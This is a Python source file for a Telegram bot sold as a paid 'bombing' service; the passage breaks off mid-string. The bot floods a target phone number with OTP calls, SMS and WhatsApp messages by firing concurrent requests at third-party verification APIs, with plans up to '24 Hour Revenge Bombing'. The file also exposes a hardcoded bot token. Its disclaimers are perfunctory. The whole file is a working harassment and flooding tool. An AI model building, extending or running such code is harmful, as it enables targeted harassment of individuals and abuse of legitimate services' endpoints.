import asyncio
import logging
import aiohttp
import json
import time
import os
import sys
import csv
import io
import zipfile
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Tuple
import random
import threading
from http.server import HTTPServer, BaseHTTPRequestHandler
import json as json_module
from collections import Counter

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler, 
    CallbackQueryHandler, ContextTypes, filters
)
from telegram.constants import ParseMode

from database import db

# ==================== CONFIGURATION ====================
BOT_TOKEN = "8526792242:AAHWUcIbXTr0tnVveVYrV8GZMgiv7Qj47ng"

LOGGING_CHAT_ID = -1002939205294

ADMIN_IDS = [7290031191]

FORCE_JOIN_CHANNEL = "@silent_methodss"
HEALTH_CHECK_PORT = int(os.environ.get("PORT", "8080"))
BOT_DEVELOPER = "@silent_is_back"
BOT_VERSION = "8.0.0"

# ==================== SESSION LIMITS ====================
USER_MAX_SESSIONS = 1
ADMIN_MAX_SESSIONS = 10

# ==================== SPEED CONFIGURATION ====================
FREE_SPEED = 40
PREMIUM_MAX_SPEED = 60
ULTRA_MAX_SPEED = 80

CONCURRENT_REQUESTS_FREE = 8
CONCURRENT_REQUESTS_PREMIUM = 12
CONCURRENT_REQUESTS_ULTRA = 16
REQUEST_TIMEOUT = 5

# ==================== PRIORITY CONFIGURATION ====================
CALL_PRIORITY = 60    # 60% Call APIs
SMS_PRIORITY = 20     # 20% SMS APIs
WHATSAPP_PRIORITY = 20 # 20% WhatsApp APIs

# ==================== PLANS CONFIGURATION ====================
PLANS = {
    "free": {
        "name": "FREE TIER",
        "duration": 5 * 60,
        "speed": FREE_SPEED,
        "max_speed": FREE_SPEED,
        "bombing_duration": "5 Minutes Bombing",
        "price": "FREE FOREVER",
        "concurrent": CONCURRENT_REQUESTS_FREE,
        "color": "⚪",
        "emoji": "🆓"
    },
    "premium": {
        "name": "PREMIUM VIP",
        "bombing_duration": "4 Hour Bombing",
        "speed": PREMIUM_MAX_SPEED,
        "max_speed": PREMIUM_MAX_SPEED,
        "prices": {
            "1_day": 29,
            "1_month": 139,
            "3_months": 319,
            "6_months": 519,
            "12_months": 1029
        },
        "concurrent": CONCURRENT_REQUESTS_PREMIUM,
        "color": "⭐",
        "emoji": "💎"
    },
    "ultra": {
        "name": "ULTRA ELITE", 
        "bombing_duration": "24 Hour Revenge Bombing",
        "speed": ULTRA_MAX_SPEED,
        "max_speed": ULTRA_MAX_SPEED,
        "prices": {
            "1_month": 239,
            "3_months": 319,
            "6_months": 519,
            "12_months": 1029
        },
        "concurrent": CONCURRENT_REQUESTS_ULTRA,
        "color": "👑",
        "emoji": "🔥"
    }
}

# ==================== GLOBAL VARIABLES ====================
active_sessions = {}
user_states = {}
bombing_messages = {}
protected_numbers = set()
apis = {"sms": {}, "call": {}, "whatsapp": {}}
api_lock = asyncio.Lock()
api_stats = {}
broadcast_messages = {}  # Store broadcast messages waiting for confirmation

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ==================== API LOADER (AUTO-LOAD ON STARTUP) ====================
async def load_apis_from_file():
    """Load APIs from apidata.json file - AUTO-LOADS ON STARTUP"""
    global apis
    
    try:
        if os.path.exists('apidata.json'):
            with open('apidata.json', 'r', encoding='utf-8') as f:
                data = json.load(f)
            
            apis = {"sms": {}, "call": {}, "whatsapp": {}}
            
            # Load SMS APIs
            if 'sms' in data:
                for country_code, api_list in data['sms'].items():
                    if country_code not in apis['sms']:
                        apis['sms'][country_code] = []
                    for api in api_list:
                        if isinstance(api, dict) and 'name' in api:
                            cleaned_api = {
                                'name': api.get('name', 'unknown'),
                                'method': api.get('method', 'POST'),
                                'url': api.get('url', ''),
                                'headers': api.get('headers', {}),
                                'identifier': api.get('identifier', 'false')
                            }
                            
                            if 'json' in api:
                                cleaned_api['json'] = api['json']
                            if 'data' in api:
                                cleaned_api['data'] = api['data']
                            if 'params' in api:
                                cleaned_api['params'] = api['params']
                            
                            apis['sms'][country_code].append(cleaned_api)
            
            # Load CALL APIs
            if 'call' in data:
                for country_code, api_list in data['call'].items():
                    if country_code not in apis['call']:
                        apis['call'][country_code] = []
                    for api in api_list:
                        if isinstance(api, dict) and 'name' in api:
                            cleaned_api = {
                                'name': api.get('name', 'unknown'),
                                'method': api.get('method', 'POST'),
                                'url': api.get('url', ''),
                                'headers': api.get('headers', {}),
                                'identifier': api.get('identifier', 'false')
                            }
                            
                            if 'json' in api:
                                cleaned_api['json'] = api['json']
                            if 'data' in api:
                                cleaned_api['data'] = api['data']
                            if 'params' in api:
                                cleaned_api['params'] = api['params']
                            
                            apis['call'][country_code].append(cleaned_api)
            
            # Load WHATSAPP APIs
            if 'whatsapp' in data:
                for country_code, api_list in data['whatsapp'].items():
                    if country_code not in apis['whatsapp']:
                        apis['whatsapp'][country_code] = []
                    for api in api_list:
                        if isinstance(api, dict) and 'name' in api:
                            cleaned_api = {
                                'name': api.get('name', 'unknown'),
                                'method': api.get('method', 'POST'),
                                'url': api.get('url', ''),
                                'headers': api.get('headers', {}),
                                'identifier': api.get('identifier', 'false')
                            }
                            if 'json' in api:
                                cleaned_api['json'] = api['json']
                            if 'data' in api:
                                cleaned_api['data'] = api['data']
                            if 'params' in api:
                                cleaned_api['params'] = api['params']
                            apis['whatsapp'][country_code].append(cleaned_api)
            
            logger.info(f"✅ APIs auto-loaded from apidata.json")
            logger.info(f"   📞 Call APIs: {sum(len(apis['call'].get(cc, [])) for cc in apis['call'])}")
            logger.info(f"   📱 SMS APIs: {sum(len(apis['sms'].get(cc, [])) for cc in apis['sms'])}")
            logger.info(f"   💬 WhatsApp APIs: {sum(len(apis['whatsapp'].get(cc, [])) for cc in apis['whatsapp'])}")
            
            return True
        else:
            logger.error("❌ apidata.json not found! Creating sample structure...")
            # Create sample API structure
            apis = {
                "sms": {"91": []},
                "call": {"91": []},
                "whatsapp": {"91": []}
            }
            return False
            
    except Exception as e:
        logger.error(f"❌ Error loading apidata.json: {e}")
        return False

# ==================== HEALTH CHECK SERVER ====================
class HealthCheckHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/health':
            response = {
                "status": "healthy",
                "bot_version": BOT_VERSION,
                "timestamp": datetime.now().isoformat(),
                "active_sessions": len(active_sessions),
                "uptime": time.time() - start_time if 'start_time' in globals() else 0
            }
            self.send_response(200)
            self.send_header('Content-Type', 'application/json')
            self.end_headers()
            self.wfile.write(json_module.dumps(response).encode())
        else:
            self.send_response(404)
            self.end_headers()
    
    def log_message(self, format, *args):
        return

def start_health_check_server():
    try:
        server = HTTPServer(('0.0.0.0', HEALTH_CHECK_PORT), HealthCheckHandler)
        print(f"✅ Health check server started on port {HEALTH_CHECK_PORT}")
        server_thread = threading.Thread(target=server.serve_forever, daemon=True)
        server_thread.start()
        return server
    except Exception as e:
        print(f"❌ Failed to start health check server: {e}")
        return None

# ==================== HELPER FUNCTIONS ====================
async def log_action(context: ContextTypes.DEFAULT_TYPE, user_id: int, username: str, first_name: str, action: str, details: str = ""):
    try:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        username = username if username else "No username"
        message = f"""
📋 User Action Log

👤 User: {first_name} (@{username})
🆔 ID: {user_id}
⏰ Time: {timestamp}
📝 Action: {action}
📄 Details: {details}
"""
        await context.bot.send_message(chat_id=LOGGING_CHAT_ID, text=message)
        logger.info(f"Action logged: {user_id} - {action}")
    except Exception as e:
        logger.error(f"Failed to log action: {e}")

def is_number_protected(phone_number: str) -> bool:
    return phone_number in protected_numbers

def can_start_session(chat_id: int) -> Tuple[bool, str]:
    user = db.get_user(chat_id)
    if not user:
        return False, "User not found"
    
    active_count = db.get_active_session_count(chat_id)
    
    if db.is_admin(chat_id):
        if active_count >= ADMIN_MAX_SESSIONS:
            return False, f"⚠️ Admin maximum sessions limit reached ({ADMIN_MAX_SESSIONS})"
    else:
        if active_count >= USER_MAX_SESSIONS:
            return False, f"⚠️ You already have an active bombing session. Stop it first with /stop"
    
    return True, "OK"

async def make_api_request(session: aiohttp.ClientSession, api_config: dict, target: str) -> bool:
    """Make a single API request with proper handling for different request types"""
    try:
        url = api_config['url']
        method = api_config.get('method', 'POST')
        headers = api_config.get('headers', {}).copy()
        
        headers.pop('Content-Length', None)
        headers.pop('content-length', None)
        
        if 'User-Agent' not in headers and 'user-agent' not in headers:
            headers['User-Agent'] = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36'
        
        if method == 'POST':
            if 'json' in api_config:
                json_data = json.dumps(api_config['json'])
                json_data = json_data.replace('{target}', target)
                json_data = json_data.replace('+91{target}', f'+91{target}')
                json_data = json_data.replace('91{target}', f'91{target}')
                
                async with session.post(url, 
                                      json=json.loads(json_data), 
                                      headers=headers, 
                                      timeout=REQUEST_TIMEOUT,
                                      ssl=False) as response:
                    await response.read()
                    return response.status in [200, 201, 202, 204, 400, 401, 403, 429]
                    
            elif 'data' in api_config:
                data = {}
                for k, v in api_config['data'].items():
                    if isinstance(v, str):
                        data[k] = v.replace('{target}', target)
                        data[k] = data[k].replace('+91{target}', f'+91{target}')
                        data[k] = data[k].replace('91{target}', f'91{target}')
                    else:
                        data[k] = v
                
                async with session.post(url, 
                                      data=data, 
                                      headers=headers, 
                                      timeout=REQUEST_TIMEOUT,
                                      ssl=False) as response:
                    await response.read()
                    return response.status in [200, 201, 202, 204, 400, 401, 403, 429]
        
        elif method == 'GET':
            params = {}
            if 'params' in api_config:
                for k, v in api_config['params'].items():
                    if isinstance(v, str):
                        params[k] = v.replace('{target}', target)
                        params[k] = params[k].replace('+91{target}', f'+91{target}')
                        params[k] = params[k].replace('91{target}', f'91{target}')
                    else:
                        params[k] = v
            
            url = url.replace('{target}', target)
            url = url.replace('+91{target}', f'+91{target}')
            url = url.replace('91{target}', f'91{target}')
            
            async with session.get(url, 
                                 params=params, 
                                 headers=headers, 
                                 timeout=REQUEST_TIMEOUT,
                                 ssl=False) as response:
                await response.read()
                return response.status in [200, 201, 202, 204, 400, 401, 403, 429]
        
        return False
    except asyncio.TimeoutError:
        logger.debug(f"Timeout for {api_config.get('name', 'Unknown')}")
        return True
    except Exception as e:
        logger.debug(f"API request failed for {api_config.get('name', 'Unknown')}: {str(e)[:50]}")
        return False

async def create_progress_bar(percentage: int) -> str:
    filled = "█" * (percentage // 10)
    empty = "░" * (10 - (percentage // 10))
    return f"{filled}{empty}"

async def format_time_duration(seconds: int) -> str:
    hours = seconds // 3600
    minutes = (seconds % 3600) // 60
    if hours > 0:
        return f"{hours}h {minutes}m"
    else:
        return f"{minutes}m"

def get_weighted_api(all_apis_dict: dict) -> Tuple[dict, str]:
    """Get API based on priority weights: 60% Call, 20% SMS, 20% WhatsApp"""
    
    available_types = []
    type_counts = {}
    
    if all_apis_dict.get('call') and len(all_apis_dict['call']) > 0:
        available_types.append('call')
        type_counts['call'] = len(all_apis_dict['call'])
    if all_apis_dict.get('sms') and len(all_apis_dict['sms']) > 0:
        available_types.append('sms')
        type_counts['sms'] = len(all_apis_dict['sms'])
    if all_apis_dict.get('whatsapp') and len(all_apis_dict['whatsapp']) > 0:
        available_types.append('whatsapp')
        type_counts['whatsapp'] = len(all_apis_dict['whatsapp'])
    
    if not available_types:
        return None, None
    
    if len(available_types) == 1:
        api_type = available_types[0]
        if all_apis_dict[api_type]:
            api = random.choice(all_apis_dict[api_type])
            return api, api_type
        return None, None
    
    rand = random.randint(1, 100)
    
    if rand <= CALL_PRIORITY and 'call' in available_types:
        api = random.choice(all_apis_dict['call'])
        return api, 'call'
    elif rand <= CALL_PRIORITY + SMS_PRIORITY and 'sms' in available_types:
        api = random.choice(all_apis_dict['sms'])
        return api, 'sms'
    elif 'whatsapp' in available_types:
        api = random.choice(all_apis_dict['whatsapp'])
        return api, 'whatsapp'
    else:
        api_type = random.choice(available_types)
        if all_apis_dict[api_type]:
            api = random.choice(all_apis_dict[api_type])
            return api, api_type
        return None, None

async def update_bombing_message(context: ContextTypes.DEFAULT_TYPE, chat_id: int, session_id: int, 
                                target: str, start_time: float, duration: int, 
                                requests_sent: int, successful: int, plan: str, max_speed: int,
                                call_count: int, sms_count: int, whatsapp_count: int,
                                call_success: int, sms_success: int, whatsapp_success: int):
    try:
        if session_id not in active_sessions:
            return
        
        elapsed = int(time.time() - start_time)
        remaining = max(0, duration - elapsed)
        
        progress = min(100, int((elapsed / duration) * 100))
        progress_bar = await create_progress_bar(progress)
        
        total_success = call_success + sms_success + whatsapp_success
        success_rate = (total_success / requests_sent * 100) if requests_sent > 0 else 0
        current_speed = requests_sent / elapsed if elapsed > 0 else 0
        
        time_elapsed = await format_time_duration(elapsed)
        time_remaining = await format_time_duration(remaining)
        
        call_sr = (call_success / max(1, call_count)) * 100 if call_count > 0 else 0
        sms_sr = (sms_success / max(1, sms_count)) * 100 if sms_count > 0 else 0
        whatsapp_sr = (whatsapp_success / max(1, whatsapp_count)) * 100 if whatsapp_count > 0 else 0
        
        message = f"""
🚀 Live Bombing Status

📱 Target: {target}
🔄 Status: 🟢 ACTIVE
📊 Progress: {progress_bar} {progress}%
⏱ Time elapsed: {time_elapsed}
⏳ Time remaining: {time_remaining}

📨 Total Requests: {requests_sent:,}
✅ Successful: {total_success:,}
📈 Success rate: {success_rate:.1f}%
⚡ Current Speed: {current_speed:.1f} reqs/sec
🔥 Max Speed: {max_speed} reqs/sec

Priority Distribution (60/20/20):
📞 CALL: {call_count:,} reqs | ✅ {call_sr:.1f}%
📱 SMS: {sms_count:,} reqs | ✅ {sms_sr:.1f}%
💬 WHATSAPP: {whatsapp_count:,} reqs | ✅ {whatsapp_sr:.1f}%

Plan: {plan.capitalize()}
👨‍💻 Developer: {BOT_DEVELOPER}

⚠️ DISCLAIMER: Use responsibly. Don't bomb emergency numbers.
"""
        
        keyboard = [
            [InlineKeyboardButton("⏹ STOP BOMBING", callback_data=f"stop_{session_id}")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        if chat_id not in bombing_messages:
            msg = await context.bot.send_message(
                chat_id=chat_id,
                text=message,
                reply_markup=reply_markup,
                parse_mode=ParseMode.HTML
            )
            bombing_messages[chat_id] = msg.message_id
        else:
            try:
                await context.bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=bombing_messages[chat_id],
                    text=message,
                    reply_markup=reply_markup,
                    parse_mode=ParseMode.HTML
                )
            except Exception as e:
                logger.debug(f"Could not edit message: {e}")
                msg = await context.bot.send_message(
                    chat_id=chat_id,
                    text=message,
                    reply_markup=reply_markup,
                    parse_mode=ParseMode.HTML
                )
                bombing_messages[chat_id] = msg.message_id
                
    except Exception as e:
        logger.error(f"Failed to update bombing message: {e}")

async def bombing_worker(session_id: int, target: str, country_code: str, 
                        context: ContextTypes.DEFAULT_TYPE, chat_id: int, plan: str, user_info: dict):
    start_time_val = time.time()
    duration = db.get_bombing_duration(plan)
    end_time_val = start_time_val + duration
    requests_sent = 0
    
    call_requests = 0
    sms_requests = 0
    whatsapp_requests = 0
    call_success = 0
    sms_success = 0
    whatsapp_success = 0
    
    plan_config = PLANS.get(plan, PLANS['free'])
    max_speed = plan_config['max_speed']
    concurrent_requests = plan_config['concurrent']
    
    all_apis_dict = {
        'call': apis.get('call', {}).get(country_code, []),
        'sms': apis.get('sms', {}).get(country_code, []),
        'whatsapp': apis.get('whatsapp', {}).get(country_code, [])
    }
    
    total_apis = sum(len(apis_list) for apis_list in all_apis_dict.values() if apis_list)
    
    if total_apis == 0:
        await context.bot.send_message(
            chat_id=chat_id,
            text=f"❌ No APIs available for country code: {country_code}"
        )
        return
    
    session_data = {
        'active': True,
        'start_time': start_time_val,
        'requests_sent': 0,
        'successful': 0,
        'api_stats': {},
        'chat_id': chat_id,
        'target': f"{country_code}{target}",
        'max_speed': max_speed,
        'plan': plan,
        'status_lock': asyncio.Lock(),
        'last_update': start_time_val,
        'last_db_update': start_time_val,
        'concurrent': concurrent_requests,
        'call_requests': 0,
        'sms_requests': 0,
        'whatsapp_requests': 0,
        'call_success': 0,
        'sms_success': 0,
        'whatsapp_success': 0
    }
    active_sessions[session_id] = session_data
    
    try:
        connector = aiohttp.TCPConnector(limit=concurrent_requests * 2, 
                                        limit_per_host=concurrent_requests,
                                        ssl=False)
        timeout = aiohttp.ClientTimeout(total=REQUEST_TIMEOUT, connect=REQUEST_TIMEOUT)
        
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as http_session:
            db_counter = 0
            
            call_count = len(all_apis_dict['call'])
            sms_count = len(all_apis_dict['sms'])
            whatsapp_count = len(all_apis_dict['whatsapp'])
            
            await context.bot.send_message(
                chat_id=chat_id,
                text=f"🎯 BOMBING INITIALIZED\n\n"
                     f"📱 Target: {country_code}{target}\n"
                     f"🌍 Country: {country_code}\n"
                     f"⚡ Plan: {plan.upper()}\n\n"
                     f"Priority Distribution:\n"
                     f"📞 CALL: {CALL_PRIORITY}%\n"
                     f"📱 SMS: {SMS_PRIORITY}%\n"
                     f"💬 WHATSAPP: {WHATSAPP_PRIORITY}%\n\n"
                     f"⚡ BOMBING IN PROGRESS...",
                parse_mode=ParseMode.HTML
            )
            
            while time.time() < end_time_val and session_data['active']:
                tasks = []
                api_types_used = []
                apis_used = []
                
                for _ in range(concurrent_requests):
                    if not session_data['active']:
                        break
                    
                    api, api_type = get_weighted_api(all_apis_dict)
                    
                    if api:
                        task = asyncio.create_task(
                            make_api_request(http_session, api, target)
                        )
                        tasks.append(task)
                        api_types_used.append(api_type)
                        apis_used.append(api)
                
                if tasks:
                    results = await asyncio.gather(*tasks, return_exceptions=True)
                    
                    for i, result in enumerate(results):
                        api_type = api_types_used[i] if i < len(api_types_used) else 'unknown'
                        is_success = isinstance(result, bool) and result
                        
                        if api_type == 'call':
                            call_requests += 1
                            if is_success:
                                call_success += 1
                        elif api_type == 'sms':
                            sms_requests += 1
                            if is_success:
                                sms_success += 1
                        elif api_type == 'whatsapp':
                            whatsapp_requests += 1
                            if is_success:
                                whatsapp_success += 1
                    
                    requests_sent += len(tasks)
                    db_counter += len(tasks)
                    
                    async with session_data['status_lock']:
                        session_data['requests_sent'] = requests_sent
                        session_data['call_requests'] = call_requests
                        session_data['sms_requests'] = sms_requests
                        session_data['whatsapp_requests'] = whatsapp_requests
                        session_data['call_success'] = call_success
                        session_data['sms_success'] = sms_success
                        session_data['whatsapp_success'] = whatsapp_success
                    
                    for i, api in enumerate(apis_used):
                        if i < len(results):
                            try:
                                db.update_api_stats(
                                    api.get('name', 'unknown'), 
                                    api_types_used[i] if i < len(api_types_used) else 'unknown', 
                                    isinstance(results[i], bool) and results[i]
                                )
                            except Exception as e:
                                logger.error(f"Failed to update API stats: {e}")
                
                if requests_sent > concurrent_requests * 2 and not session_data.get('logged_start'):
                    session_data['logged_start'] = True
                    await log_action(
                        context, 
                        user_info['id'], 
                        user_info['username'], 
                        user_info['first_name'],
                        "Started bombing",
                        f"Target: {country_code}{target}, Plan: {plan}"
                    )
                
                current_time = time.time()
                if current_time - session_data['last_update'] >= 3:
                    await update_bombing_message(
                        context, chat_id, session_id, f"{country_code}{target}", start_time_val, 
                        duration, requests_sent, 0, plan, max_speed,
                        call_requests, sms_requests, whatsapp_requests,
                        call_success, sms_success, whatsapp_success
                    )
                    session_data['last_update'] = current_time
                
                if db_counter >= 100:
                    total_success = call_success + sms_success + whatsapp_success
                    try:
                        db.update_bombing_stats(session_id, db_counter, total_success)
                    except Exception as e:
                        logger.error(f"Failed to update bombing stats: {e}")
                    db_counter = 0
                
                await asyncio.sleep(0.05)
    
    except Exception as e:
        logger.error(f"Bombing worker error: {e}")
        await context.bot.send_message(
            chat_id=chat_id,
            text=f"❌ Error during bombing: {str(e)[:100]}"
        )
    finally:
        if db_counter > 0:
            total_success = call_success + sms_success + whatsapp_success
            try:
                db.update_bombing_stats(session_id, db_counter, total_success)
            except Exception as e:
                logger.error(f"Failed to update bombing stats: {e}")
        
        if session_data['active']:
            session_data['active'] = False
            try:
                db.end_bombing_session(session_id)
            except Exception as e:
                logger.error(f"Failed to end session: {e}")
        
        try:
            elapsed = time.time() - start_time_val
            total_success = call_success + sms_success + whatsapp_success
            success_rate = (total_success / requests_sent * 100) if requests_sent > 0 else 0
            elapsed_formatted = await format_time_duration(int(elapsed))
            
            call_success_rate = (call_success / max(1, call_requests)) * 100 if call_requests > 0 else 0
            sms_success_rate = (sms_success / max(1, sms_requests)) * 100 if sms_requests > 0 else 0
            whatsapp_success_rate = (whatsapp_success / max(1, whatsapp_requests)) * 100 if whatsapp_requests > 0 else 0
            
            completion_msg = f"""
✅ Bombing Session Completed

📱 Target: {country_code}{target}
📊 Total Requests: {requests_sent:,}
✅ Successful: {total_success:,}
📈 Success Rate: {success_rate:.1f}%
⏱ Duration: {elapsed_formatted}
⚡ Average Speed: {requests_sent/max(1, elapsed):.1f} reqs/sec

Final Statistics:
📞 CALL (60%): {call_requests:,} reqs | ✅ {call_success_rate:.1f}%
📱 SMS (20%): {sms_requests:,} reqs | ✅ {sms_success_rate:.1f}%
💬 WHATSAPP (20%): {whatsapp_requests:,} reqs | ✅ {whatsapp_success_rate:.1f}%

Plan Used: {plan_config['name']}
👨‍💻 Developer: {BOT_DEVELOPER}

⚠️ DISCLAIMER: Use responsibly. Don't bomb emergency numbers.
"""
            
            await context.bot.send_message(
                chat_id=chat_id, 
                text=completion_msg,
                parse_mode=ParseMode.HTML
            )
            
            if chat_id in bombing_messages:
                try:
                    await context.bot.delete_message(chat_id=chat_id, message_id=bombing_messages[chat_id])
                    del bombing_messages[chat_id]
                except:
                    pass
            
            await log_action(
                context, 
                user_info['id'], 
                user_info['username'], 
                user_info['first_name'],
                "Bombing session completed",
                f"Target: {country_code}{target}, Requests: {requests_sent}, Success: {total_success}"
            )
        except Exception as e:
            logger.error(f"Failed to send completion message: {e}")
        
        if session_id in active_sessions:
            del active_sessions[session_id]

async def check_channel_membership(user_id: int, context: ContextTypes.DEFAULT_TYPE) -> bool:
    try:
        member = await context.bot.get_chat_member(FORCE_JOIN_CHANNEL, user_id)
        if member.status in ['member', 'administrator', 'creator']:
            return True
        return False
    except Exception as e:
        logger.error(f"Error checking channel membership: {e}")
        return False

def create_feature_grid():
    features = """
PREMIUM FEATURES

📞 60% CALL PRIORITY     📱 20% SMS PRIORITY
💬 20% WHATSAPP PRIORITY 🔥 MAX 80 REQS/SEC
🚀 HIGH SPEED           📊 LIVE TRACKING
💎 PRIORITY SUPPORT     🛡️ ADMIN PROTECTION
"""
    return features

# ==================== MESSAGE HANDLER ====================
async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    text = update.message.text
    
    # Handle broadcast confirmation
    if chat_id in broadcast_messages and text.upper() == "YES":
        message = broadcast_messages[chat_id]
        del broadcast_messages[chat_id]
        
        users = db.get_all_users()
        await update.message.reply_text(f"📢 Broadcasting to {len(users)} users...")
        
        success_count = 0
        fail_count = 0
        
        for user in users:
            try:
                await context.bot.send_message(
                    chat_id=user['chat_id'],
                    text=f"📢 BROADCAST MESSAGE\n\n{message}",
                    parse_mode=ParseMode.HTML
                )
                success_count += 1
                await asyncio.sleep(0.05)  # Small delay to avoid flooding
            except Exception as e:
                fail_count += 1
                logger.error(f"Failed to send broadcast to {user['chat_id']}: {e}")
        
        await update.message.reply_text(
            f"✅ Broadcast completed!\n"
            f"📨 Sent: {success_count}\n"
            f"❌ Failed: {fail_count}"
        )
        return
    elif chat_id in broadcast_messages:
        del broadcast_messages[chat_id]
        await update.message.reply_text("❌ Broadcast cancelled.")
        return
    
    # Handle number input for bombing
    if chat_id in user_states and user_states[chat_id].get('waiting_for_number'):
        # Validate phone number
        if not text.isdigit() or len(text) < 10:
            await update.message.reply_text("❌ Invalid number format. Please enter country code + number (e.g., 911234567890)")
            return
        
        country_code = text[:2]  # Assume first 2 digits are country code
        target = text[2:]
        
        # Check if number is protected
        if is_number_protected(text):
            await update.message.reply_text("🛡️ This number is protected and cannot be bombed.")
            del user_states[chat_id]
            return
        
        user = db.get_user(chat_id)
        if not user:
            await update.message.reply_text("❌ User not found. Please /start first.")
            del user_states[chat_id]
            return
        
        plan = user['plan']
        can_start, reason = can_start_session(chat_id)
        if not can_start:
            await update.message.reply_text(f"❌ {reason}")
            del user_states[chat_id]
            return
        
        speed = PLANS[plan]['max_speed']
        session_id = db.create_bombing_session(chat_id, text, plan, speed)
        
        del user_states[chat_id]
        
        user_info = {
            'id': chat_id,
            'username': update.effective_user.username,
            'first_name': update.effective_user.first_name
        }
        
        asyncio.create_task(bombing_worker(
            session_id, target, country_code, context, chat_id, plan, user_info
        ))

# ==================== USER COMMANDS ====================
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    chat_id = update.effective_chat.id
    
    is_member = await check_channel_membership(user.id, context)
    if not is_member:
        keyboard = [
            [InlineKeyboardButton("📢 JOIN CHANNEL", url=f"https://t.me/{FORCE_JOIN_CHANNEL.replace('@', '')}"),
             InlineKeyboardButton("✅ VERIFIED", callback_data="verify_join")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await update.message.reply_text(
            f"🔒 ACCESS RESTRICTED\n\n"
            f"⚠️ Mandatory Channel Membership Required\n\n"
            f"📢 Channel: {FORCE_JOIN_CHANNEL}\n"
            f"👑 Purpose: Updates & Announcements\n"
            f"🔓 Access: Required for bot usage\n\n"
            f"After joining:\n"
            f"1. Click '✅ VERIFIED' button\n"
            f"2. Send /start again\n\n"
            f"👨‍💻 Developer: {BOT_DEVELOPER}",
            reply_markup=reply_markup,
            parse_mode=ParseMode.HTML
        )
        return
    
    await log_action(context, user.id, user.username, user.first_name, "/start command")
    
    db.add_user(chat_id, user.username, user.first_name, user.last_name)
    
    if chat_id in ADMIN_IDS:
        db.set_admin(chat_id, 1)
    
    user_data = db.get_user(chat_id)
    if user_data and user_data.get('is_banned'):
        await update.message.reply_text("❌ You have been banned from using this bot.")
        return
    
    feature_grid = create_feature_grid()
    
    welcome_text = f"""
✨ WELCOME {user.first_name}! ✨

🚀 REVOLUTIONARY BOMBING EXPERIENCE
Experience the most advanced bombing bot with intelligent priority distribution.

{feature_grid}

Priority Distribution:
• 📞 CALL: {CALL_PRIORITY}% - Voice OTP Calls
• 📱 SMS: {SMS_PRIORITY}% - SMS OTP
• 💬 WHATSAPP: {WHATSAPP_PRIORITY}% - WhatsApp OTP

Plans & Pricing:
{PLANS['free']['emoji']} {PLANS['free']['name']}
• ⏱️ {PLANS['free']['bombing_duration']}
• ⚡ {PLANS['free']['speed']} reqs/sec
• 💰 {PLANS['free']['price']}

{PLANS['premium']['emoji']} {PLANS['premium']['name']}
• ⏱️ {PLANS['premium']['bombing_duration']}
• ⚡ MAX {PLANS['premium']['max_speed']} reqs/sec
• 💰 From ₹29/day

{PLANS['ultra']['emoji']} {PLANS['ultra']['name']}
• ⏱️ {PLANS['ultra']['bombing_duration']}
• ⚡ MAX {PLANS['ultra']['max_speed']} reqs/sec
• 💰 From ₹239/month

⚠️ IMPORTANT DISCLAIMER:
• Use responsibly and ethically
• Do NOT target emergency numbers
• Bot owner is NOT responsible for misuse
• Violators will be permanently banned

📢 Channel: {FORCE_JOIN_CHANNEL}
👨‍💻 Developer: {BOT_DEVELOPER}
"""
    
    keyboard = [
        [InlineKeyboardButton("💣 LAUNCH BOMBING", callback_data="start_bombing"),
         InlineKeyboardButton("💰 VIEW PLANS", callback_data="buy_premium")],
        [InlineKeyboardButton("👤 MY PROFILE", callback_data="my_account"),
         InlineKeyboardButton("🆘 HELP", callback_data="help_menu")],
        [InlineKeyboardButton("📢 JOIN CHANNEL", url=f"https://t.me/{FORCE_JOIN_CHANNEL.replace('@', '')}")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(welcome_text, reply_markup=reply_markup, parse_mode=ParseMode.HTML)

async def bomb_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    user = update.effective_user
    
    if update.callback_query:
        await update.callback_query.answer()
        message = update.callback_query.message
    else:
        message = update.message
    
    is_member = await check_channel_membership(user.id, context)
    if not is_member:
        keyboard = [
            [InlineKeyboardButton("📢 JOIN CHANNEL", url=f"https://t.me/{FORCE_JOIN_CHANNEL.replace('@', '')}")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await message.reply_text(
            f"⚠️ ACCESS DENIED\n\nJoin required channel: {FORCE_JOIN_CHANNEL}",
            reply_markup=reply_markup, parse_mode=ParseMode.HTML
        )
        return
    
    await log_action(context, user.id, user.username, user.first_name, "/bomb command")
    
    can_bomb, reason = db.can_user_bomb(chat_id)
    if not can_bomb:
        await message.reply_text(f"❌ {reason}")
        return
    
    can_start, start_reason = can_start_session(chat_id)
    if not can_start:
        await message.reply_text(f"❌ {start_reason}")
        return
    
    user_data = db.get_user(chat_id)
    if not user_data:
        await message.reply_text("❌ User not found. Please /start again.")
        return
    
    plan = user_data['plan']
    plan_config = PLANS.get(plan, PLANS['free'])
    
    await message.reply_text(
        f"🎯 TARGET ACQUISITION\n\n"
        f"🚀 READY FOR LAUNCH\n\n"
        f"📡 PLAN: {plan_config['emoji']} {plan_config['name']}\n"
        f"⏱️ DURATION: {plan_config['bombing_duration']}\n"
        f"⚡ MAX SPEED: {plan_config['max_speed']} reqs/sec\n"
        f"🔢 CONCURRENT: {plan_config['concurrent']} threads\n\n"
        f"Priority Distribution:\n"
        f"📞 CALL: {CALL_PRIORITY}%\n"
        f"📱 SMS: {SMS_PRIORITY}%\n"
        f"💬 WHATSAPP: {WHATSAPP_PRIORITY}%\n\n"
        f"📱 ENTER TARGET PHONE NUMBER:\n"
        f"911234567890 (India: 91 + 10-digit)\n\n"
